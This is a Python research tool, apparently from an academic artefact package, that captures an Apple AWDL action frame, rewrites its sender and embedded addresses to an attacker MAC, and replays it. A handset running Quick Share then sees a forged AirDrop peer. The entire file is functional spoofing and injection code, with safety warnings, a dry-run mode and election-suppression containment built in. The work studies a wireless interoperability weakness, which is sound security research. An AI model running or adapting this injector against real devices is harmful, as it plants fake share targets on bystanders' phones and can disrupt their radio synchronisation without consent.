#!/usr/bin/env python3
"""inject_service.py. Injects a service record: pins an AWDL action-frame
template to one chosen sender, rewrites it to come from the attacker's address,
and replays it, so that the handset sees a fabricated peer advertising the
chosen sender's own DNS-SD service records.

Part of the artefact package for the monitor-mode radio route against
com.google.android.mosey (Quick Share AirDrop interoperability). This route was
built and then judged not worth completing, and nothing in this component
produced a number in the paper. Read 11_radio_tooling/README.md first.

Method:
    A template is captured from the air rather than composed, and it is pinned
    to exactly one sender with --template-from. Pinning is the whole point of
    this tool. Its predecessor, 12_superseded/taskc_inject_fixed.py, accepted a
    template from any sender that was not itself:

        if d and d["sender"] != "02:02:02:02:02:02":

    so the template was whichever AWDL frame arrived first. In practice that
    was the handset's own frame, so two runs replayed the handset's own AirDrop
    records back at it and the handset discovered itself under the attacker's
    address. That effect is wanted here, but sourced from the Apple device, so
    that the fabricated instance carries Apple's service records and an SRV
    port of 8770 rather than the handset's own ephemeral port.

    The template is then rewritten and replayed at a fixed rate. Address 2 in
    the 802.11 header becomes the attacker's address; every embedded copy of
    the original sender's address inside the Data Path State and Sync Tree
    elements is substituted by byte search rather than by offset, because the
    Data Path State layout is conditional on its own flag word; the sequence
    number and both AWDL timestamps advance on every frame, so that the
    replay is not treated as a stale retransmission; and the element chain is
    rebuilt rather than patched in place, because rewriting the hostname
    element can change its length.

    What this tool deliberately does not do is win the election. The study had
    already established that winning was neither necessary nor sufficient, and
    a winning claim takes over the synchronisation tree of every Apple device
    in radio range. The self metric is therefore forced to 1 by default, which
    is what --suppress-election means, and it is a containment control rather
    than a tuning parameter.

    Frame layout, verified against the capture corpus and `owl` src/frame.h:

        [radiotap, its length in bytes 2 and 3, little endian]
        [802.11 management header, 24 bytes]
            0      frame control, 0xd0 = action
            4..10  addr1, ff:ff:ff:ff:ff:ff for a broadcast frame
            10..16 addr2, the sender; this is what is rewritten
            16..22 addr3 = 00:25:00:ff:94:73, the AWDL BSSID
            22..24 sequence control
        [AWDL fixed header, 16 bytes, from offset 24]
            24     category 0x7f
            25..28 OUI 00 17 f2
            28     type 0x08
            29     version
            30     subtype, 0 = PSF, 3 = MIF
            31     reserved
            32..36 phy transmit time, u32 little endian
            36..40 target transmit time, u32 little endian
        [elements, from offset 40] type(1) length(2 LE) value(length)

SAFETY
    This tool transmits on a licensed band, and what it transmits is a forged
    peer advertisement. It puts no consent prompt on any screen by itself, but
    the fabricated instance appears in the share sheet of every device in radio
    range that is listening, not only the device under test, and there is no
    consent for that. Run it only in a room with no third-party Apple device
    close enough to hear it, against devices you own or hold written
    authorisation to test.

    This tool does not check the room and does not set the transmit power. It
    radiates at whatever the interface is already set to, so reduce the power
    first, which 01_bringup.sh does, and read a roll call of what is audible
    first, which 03_election/session.py prints. --dry-run captures, rewrites
    and prints without transmitting, and every variant should be dry-run
    before any of it goes on the air.

REQUIREMENTS
    Linux, Python 3, standard library only, and root, for a raw AF_PACKET
    socket. No scapy. An adapter already in monitor mode on the AWDL channel
    under test; this tool checks neither.

    Hardware: tier 4. One monitor-mode adapter, an Apple device with its
    AirDrop sheet open and set to Everyone, and a handset with Quick Share
    open. There is no offline mode: the template has to come off the air.

USAGE
    sudo ./inject_service.py --iface IFACE --template-from MAC [options]

    sudo ./inject_service.py --iface wlan2 \\
        --template-from <the Apple device's AWDL address> \\
        --our-mac 02:02:02:02:02:02 --outdir out --dry-run

    sudo ./inject_service.py --iface wlan2 \\
        --template-from <the Apple device's AWDL address> \\
        --arpa-name Meeting-iPad --unicast-to <the handset's AWDL address> \\
        --rate 10 --duration 120 --outdir out

    The Apple device's AWDL address is not its Wi-Fi address. Take it from a
    capture, or from the roll call 03_election/session.py prints.

OUTPUT
    A census of every AWDL sender heard with the pinned one marked, the
    template's element inventory with each type named, whether the template
    carries a Service Response element at all, the list of rewrites applied,
    a hex dump of the first 96 bytes of the frame to be transmitted, and four
    self-checks over the rewritten frame. Two files are written under --outdir:
    template.bin, the captured template, and injected.bin, the exact bytes
    transmitted.

    Exit codes: 0 ran, 2 no template was heard, 3 the template carries no
    Service Response element and --require-service is in force, 4 the
    rewritten frame failed its own self-checks.
"""

import argparse
import binascii
import collections
import os
import signal
import socket
import struct
import sys
import time

AWDL_BSSID = bytes.fromhex("002500ff9473")
APPLE_OUI = bytes.fromhex("0017f2")
BCAST = b"\xff" * 6

DOT11_HDR = 24
AWDL_HDR = 16
TLV_START = DOT11_HDR + AWDL_HDR          # 40
OFF_ADDR1 = 4
OFF_ADDR2 = 10
OFF_ADDR3 = 16
OFF_SEQCTL = 22
OFF_CATEGORY = DOT11_HDR + 0
OFF_TYPE = DOT11_HDR + 4
OFF_VERSION = DOT11_HDR + 5
OFF_SUBTYPE = DOT11_HDR + 6
OFF_PHYTX = DOT11_HDR + 8
OFF_TARGETTX = DOT11_HDR + 12

# OWL src/frame.h enum awdl_tlvs
TLV_NAMES = {
    0: "SSTH request", 1: "service request", 2: "SERVICE RESPONSE",
    4: "sync params", 5: "election params v1", 6: "service params",
    7: "enhanced data rate caps", 8: "enhanced data rate op", 9: "infra",
    10: "invite", 11: "dbg string", 12: "DATA PATH STATE",
    13: "encapsulated IP", 14: "dp dbg pkt", 15: "dp dbg af",
    16: "ARPA (hostname)", 17: "ieee80211 container", 18: "chan seq",
    20: "sync tree", 21: "version", 22: "bloom filter", 23: "nan sync",
    24: "ELECTION PARAMS V2",
}

# Minimal radiotap: version 0, pad 0, len 8, present flags 0.
RADIOTAP_TX = bytes.fromhex("00000800" "00000000")

stats = collections.Counter()


def macbytes(s):
    """Turn a colon- or hyphen-separated link-layer address into six raw bytes."""
    return bytes.fromhex(s.replace(":", "").replace("-", ""))


def macstr(b):
    """Turn six raw bytes into a colon-separated link-layer address."""
    return ":".join("%02x" % x for x in b)


def radiotap_len(raw):
    """Length of the radiotap header, or None when the header is not usable.

    The length is a field in bytes 2 and 3, not a constant. Assuming a
    constant is what stopped the earliest injector in this study from ever
    parsing a frame; see 12_superseded/taskc_inject_PREVIOUS.py.
    """
    if len(raw) < 8 or raw[0] != 0:
        return None
    (ln,) = struct.unpack_from("<H", raw, 2)
    return ln if 8 <= ln <= len(raw) else None


def is_awdl_action(f):
    """802.11 action frame carrying Apple's AWDL vendor payload."""
    if len(f) < TLV_START:
        return False
    if f[0] & 0xFC != 0xD0:
        return False
    if f[OFF_ADDR3:OFF_ADDR3 + 6] != AWDL_BSSID:
        return False
    return (f[OFF_CATEGORY] == 0x7F
            and f[OFF_CATEGORY + 1:OFF_CATEGORY + 4] == APPLE_OUI
            and f[OFF_TYPE] == 0x08)


def walk_tlvs(f):
    """Yield (tlv_type, header_offset, value_offset, value_length)."""
    i = TLV_START
    n = len(f)
    while i + 3 <= n:
        t = f[i]
        (ln,) = struct.unpack_from("<H", f, i + 1)
        if i + 3 + ln > n:
            break
        yield t, i, i + 3, ln
        i += 3 + ln


def tlv_inventory(f):
    """Return [(element type, value length)] for the whole element chain."""
    return [(t, ln) for t, _, _, ln in walk_tlvs(f)]


def hexdump(b, width=16, limit=None):
    """Render bytes as an offset, hex and printable-character dump.

    Args:
        b: the bytes to render.
        width: bytes per line.
        limit: stop after this many bytes and say how many were left.
    """
    out = []
    data = b if limit is None else b[:limit]
    for off in range(0, len(data), width):
        chunk = data[off:off + width]
        h = " ".join("%02x" % c for c in chunk)
        a = "".join(chr(c) if 32 <= c < 127 else "." for c in chunk)
        out.append("  %04x  %-*s  %s" % (off, width * 3 - 1, h, a))
    if limit is not None and len(b) > limit:
        out.append("  ... %d more bytes" % (len(b) - limit))
    return "\n".join(out)


# --------------------------------------------------------------------------
# rewriting


def rewrite(template, our_mac, src_mac, opts, seq, tsf):
    """Rewrite one captured template into the frame to transmit.

    Substitutes the source address in the 802.11 header and in every embedded
    copy inside the Data Path State and Sync Tree elements, advances the
    sequence number and both timestamps, applies the election suppression and
    the optional hostname rewrite, and rebuilds the element chain.

    Args:
        template: the captured frame, 802.11 onwards, radiotap stripped.
        our_mac: the attacker's address, as six raw bytes.
        src_mac: the template sender's address, as six raw bytes.
        opts: the parsed argument namespace.
        seq: the 802.11 sequence number to write.
        tsf: the value to write into both AWDL timestamps.

    Returns:
        (frame, changes) where changes is a list of one-line descriptions of
        every substitution made, for the caller to print.
    """
    f = bytearray(template)
    changes = []

    f[OFF_ADDR2:OFF_ADDR2 + 6] = our_mac
    changes.append("addr2 %s -> %s" % (macstr(src_mac), macstr(our_mac)))

    if opts.unicast_to:
        f[OFF_ADDR1:OFF_ADDR1 + 6] = macbytes(opts.unicast_to)
        changes.append("addr1 -> %s (unicast)" % opts.unicast_to)

    struct.pack_into("<H", f, OFF_SEQCTL, (seq & 0x0FFF) << 4)
    struct.pack_into("<I", f, OFF_PHYTX, tsf & 0xFFFFFFFF)
    struct.pack_into("<I", f, OFF_TARGETTX, tsf & 0xFFFFFFFF)

    # Rebuild the TLV region, because the ARPA rewrite can change lengths.
    head = bytes(f[:TLV_START])
    rebuilt = bytearray()

    for t, hoff, voff, vlen in walk_tlvs(bytes(f)):
        val = bytearray(f[voff:voff + vlen])

        if t in (12, 20):
            # Data Path State and Sync Tree embed raw MACs. The Data Path State
            # layout is conditional on its flag word, so do not index into it:
            # substitute by byte search, which is layout independent.
            n = 0
            i = val.find(src_mac)
            while i != -1:
                val[i:i + 6] = our_mac
                n += 1
                i = val.find(src_mac, i + 6)
            if n:
                changes.append("TLV %d: replaced %d embedded copies of the "
                               "source MAC" % (t, n))

        if t == 24 and opts.suppress_election:
            # awdl_election_params_v2_tlv: master(6) sync(6) master_counter(4)
            # distance(4) master_metric(4) self_metric(4) unknown(4)
            # reserved(4) self_counter(4)
            if len(val) >= 28:
                old = struct.unpack_from("<I", val, 24)[0]
                struct.pack_into("<I", val, 24, opts.self_metric)
                val[6:12] = our_mac          # sync_addr = us
                changes.append("TLV 24: self_metric %d -> %d, sync_addr -> us"
                               % (old, opts.self_metric))

        if t == 5 and opts.suppress_election and opts.suppress_v1:
            # awdl_election_params_tlv: flags(1) id(2) distancetop(1)
            # unknown(1) top_master(6) top_metric(4) self_metric(4) pad(2)
            # NOTE: the corpus places `id` one byte later than OWL's struct.
            # Only the last 4-byte metric before the 2-byte pad is touched, so
            # the write is anchored from the END of the value and is immune to
            # that ambiguity.
            if len(val) >= 21:
                off = len(val) - 6          # self_metric, then 2 bytes pad
                old = struct.unpack_from("<I", val, off)[0]
                struct.pack_into("<I", val, off, opts.self_metric)
                changes.append("TLV 5: self_metric %d -> %d (offset %d from "
                               "value start)" % (old, opts.self_metric, off))

        if t == 16 and opts.arpa_name:
            # flags(1) name_length(1) name[n] suffix(2)
            if len(val) >= 4:
                old_len = val[1]
                suffix = bytes(val[2 + old_len:])
                name = opts.arpa_name.encode()
                val = bytearray([val[0], len(name)]) + name + suffix
                changes.append("TLV 16: hostname -> %r" % opts.arpa_name)

        rebuilt += bytes([t]) + struct.pack("<H", len(val)) + bytes(val)

    return head + bytes(rebuilt), changes


# --------------------------------------------------------------------------


def main():
    """Capture a pinned template, rewrite it, self-check it, and replay it."""
    p = argparse.ArgumentParser(description=__doc__,
                                formatter_class=argparse.RawDescriptionHelpFormatter)
    p.add_argument("--iface", required=True,
                   help="monitor-mode interface to listen and transmit on. It "
                        "must already be in monitor mode, on the channel under "
                        "test, with its transmit power turned down; this tool "
                        "checks none of that")
    p.add_argument("--template-from", required=True,
                   help="build the template only from this sender address. "
                        "This is the whole point of this tool: use the Apple "
                        "device's AWDL address, which is the only source of a "
                        "template carrying Apple's own service records and an "
                        "SRV port of 8770. It is not the device's Wi-Fi address")
    p.add_argument("--our-mac", default="02:02:02:02:02:02",
                   help="the attacker's AWDL address, written into 802.11 "
                        "addr2 and over every embedded copy of the template "
                        "sender's address. It must match the address the data "
                        "path holds, whether that is awdl0 under `owl` or the "
                        "TAP device from awdl_bridge.py, or the handset will "
                        "answer to an address nothing is listening on")
    p.add_argument("--listen", type=float, default=20.0,
                   help="seconds to listen for a template before transmitting. "
                        "Raise it when the devices are idle: AWDL is nearly "
                        "silent without a transfer, and only about one frame in "
                        "five carries a Service Response element")
    p.add_argument("--rate", type=float, default=10.0,
                   help="frames per second to transmit. Apple sends a Master "
                        "Indication Frame about every 110 ms, so 10 per second "
                        "is the comparable rate. Much slower and the receiver "
                        "forgets the fabricated peer between frames")
    p.add_argument("--duration", type=float, default=0.0,
                   help="seconds to transmit for. 0 means until interrupted. "
                        "Longer affects every Apple device in range for longer")
    p.add_argument("--require-service", action="store_true", default=True,
                   help="refuse to transmit unless the template carries a "
                        "Service Response element, type 2. On by default. "
                        "Without one the injection inserts a peer but creates "
                        "no discoverable AirDrop instance")
    p.add_argument("--no-require-service", dest="require_service",
                   action="store_false",
                   help="transmit even when the template carries no Service "
                        "Response element. Only to test whether bare peer "
                        "insertion is observable on its own")
    p.add_argument("--suppress-election", action="store_true", default=True,
                   help="force the election metric in both records down to "
                        "--self-metric, and name the attacker as its own sync "
                        "address. On by default. This is a containment "
                        "control, not a tuning parameter: without it the "
                        "replayed frame carries the template's own winning "
                        "metric and can take over the synchronisation tree of "
                        "every Apple device in radio range")
    p.add_argument("--no-suppress-election", dest="suppress_election",
                   action="store_false",
                   help="do not suppress the election metric. Do not use this "
                        "outside a shielded enclosure")
    p.add_argument("--suppress-v1", action="store_true", default=True,
                   help="apply the same suppression to the version-1 election "
                        "record, element 5, as well as to element 24. On by "
                        "default. Both records travel in every frame and the "
                        "receiver parses both, so suppressing only one leaves "
                        "a frame that still carries a winning claim")
    p.add_argument("--no-suppress-v1", dest="suppress_v1",
                   action="store_false",
                   help="suppress element 24 only and leave element 5 as the "
                        "template had it. Diagnostic only")
    p.add_argument("--self-metric", type=int, default=1,
                   help="the metric written by --suppress-election. Default 1, "
                        "which is what the handset's own daemon advertises "
                        "while it has no master, and is below anything a real "
                        "Apple device draws")
    p.add_argument("--arpa-name", default=None,
                   help="rewrite the hostname element, type 16, to this name, "
                        "for example Meeting-iPad. The element is rebuilt "
                        "rather than patched, because the name length changes")
    p.add_argument("--unicast-to", default=None,
                   help="address the frame to this device instead of "
                        "broadcasting it, normally the handset's AWDL address. "
                        "This reduces what reaches bystanders and should be "
                        "set whenever the target's address is known")
    p.add_argument("--outdir", default="out",
                   help="directory for template.bin and injected.bin. Use one "
                        "directory per session")
    p.add_argument("--dry-run", action="store_true",
                   help="listen, build, self-check and print, and transmit "
                        "nothing. Do this before every real run")
    args = p.parse_args()

    os.makedirs(args.outdir, exist_ok=True)
    our_mac = macbytes(args.our_mac)
    want_src = macbytes(args.template_from)

    s = socket.socket(socket.AF_PACKET, socket.SOCK_RAW, socket.htons(0x0003))
    s.bind((args.iface, 0))
    s.settimeout(0.5)

    print("listening on %s for %.0f s, template source pinned to %s"
          % (args.iface, args.listen, args.template_from))

    template = None
    template_src = None
    senders = collections.Counter()
    deadline = time.time() + args.listen

    while time.time() < deadline:
        try:
            raw = s.recv(65535)
        except socket.timeout:
            continue
        stats["frames"] += 1
        rl = radiotap_len(raw)
        if rl is None:
            stats["bad_radiotap"] += 1
            continue
        f = raw[rl:]
        if not is_awdl_action(f):
            stats["not_awdl"] += 1
            continue
        stats["awdl"] += 1
        src = f[OFF_ADDR2:OFF_ADDR2 + 6]
        senders[macstr(src)] += 1
        if src == our_mac:
            stats["own_frames_seen"] += 1
            continue
        if src != want_src:
            continue
        stats["from_pinned_source"] += 1
        inv = dict(tlv_inventory(f))
        # Prefer a MIF (subtype 3) that actually carries a service response.
        better = (template is None
                  or (2 in inv and f[OFF_SUBTYPE] == 3
                      and not (2 in dict(tlv_inventory(template))
                               and template[OFF_SUBTYPE] == 3)))
        if better:
            template = f
            template_src = src

    print("\nAWDL senders heard:")
    for m, c in senders.most_common():
        mark = "  <-- pinned" if m == args.template_from else ""
        print("  %s  %5d frames%s" % (m, c, mark))
    print("\ncounters: %s" % dict(stats))

    if template is None:
        print("\nNO TEMPLATE. Nothing was transmitted.")
        print("  - is the iPad's AirDrop sheet open and set to Everyone?")
        print("  - is %s really the iPad's *AWDL* MAC? It is not the Wi-Fi MAC."
              % args.template_from)
        print("  - are you on the right channel? Apple uses 6, 44 and 149.")
        return 2

    inv = tlv_inventory(template)
    print("\ntemplate: %d bytes, subtype %d, from %s"
          % (len(template), template[OFF_SUBTYPE], macstr(template_src)))
    print("TLVs present:")
    for t, ln in inv:
        print("  %3d  len %4d  %s" % (t, ln, TLV_NAMES.get(t, "?")))

    have_service = any(t == 2 for t, _ in inv)
    print("\nservice response TLV (type 2) present: %s" % have_service)
    if not have_service:
        print("  This template carries no DNS-SD records. Injecting it will")
        print("  insert a peer but will NOT create a discoverable AirDrop")
        print("  instance. That is ladder rung 5 without rung 7.")
        if args.require_service:
            print("  Refusing to transmit (--no-require-service to override).")
            return 3

    seq0 = struct.unpack_from("<H", template, OFF_SEQCTL)[0] >> 4
    tsf0 = struct.unpack_from("<I", template, OFF_PHYTX)[0]
    frame, changes = rewrite(template, our_mac, template_src, args, seq0, tsf0)

    print("\nrewrites applied:")
    for c in changes:
        print("  - %s" % c)

    with open(os.path.join(args.outdir, "template.bin"), "wb") as fh:
        fh.write(template)
    with open(os.path.join(args.outdir, "injected.bin"), "wb") as fh:
        fh.write(frame)
    print("\nfirst 96 bytes of the frame to be transmitted:")
    print(hexdump(frame, limit=96))

    # self-checks
    ok = True
    if frame[OFF_ADDR2:OFF_ADDR2 + 6] != our_mac:
        print("SELF-CHECK FAILED: addr2 is not our MAC"); ok = False
    if frame[OFF_ADDR3:OFF_ADDR3 + 6] != AWDL_BSSID:
        print("SELF-CHECK FAILED: addr3 is not the AWDL BSSID"); ok = False
    if not is_awdl_action(frame):
        print("SELF-CHECK FAILED: rewritten frame no longer parses"); ok = False
    if [t for t, _ in tlv_inventory(frame)] != [t for t, _ in inv]:
        print("SELF-CHECK FAILED: TLV inventory changed"); ok = False
    if want_src in frame[TLV_START:]:
        print("WARNING: the source MAC still appears inside the TLV region")
    print("self-check %s" % ("OK" if ok else "FAILED"))
    if not ok:
        return 4

    if args.dry_run:
        print("\n--dry-run: transmitted nothing.")
        return 0

    print("\ntransmitting at %.1f Hz. Ctrl-C to stop." % args.rate)
    stop = {"v": False}
    signal.signal(signal.SIGINT, lambda *_: stop.__setitem__("v", True))

    period = 1.0 / args.rate
    end = time.time() + args.duration if args.duration else float("inf")
    seq = seq0
    tsf = tsf0
    sent = 0
    t_next = time.time()
    while not stop["v"] and time.time() < end:
        seq = (seq + 1) & 0x0FFF
        tsf = (tsf + int(period * 1e6)) & 0xFFFFFFFF
        frame, _ = rewrite(template, our_mac, template_src, args, seq, tsf)
        try:
            s.send(RADIOTAP_TX + frame)
            sent += 1
        except OSError as e:
            print("inject failed: %s" % e)
            break
        t_next += period
        time.sleep(max(0.0, t_next - time.time()))

    print("\nsent %d frames" % sent)
    print("Confirm they were really radiated, in another shell:")
    print("  tcpdump -ni %s -c 5 'wlan addr2 %s'" % (args.iface, args.our_mac))
    return 0


if __name__ == "__main__":
    sys.exit(main())
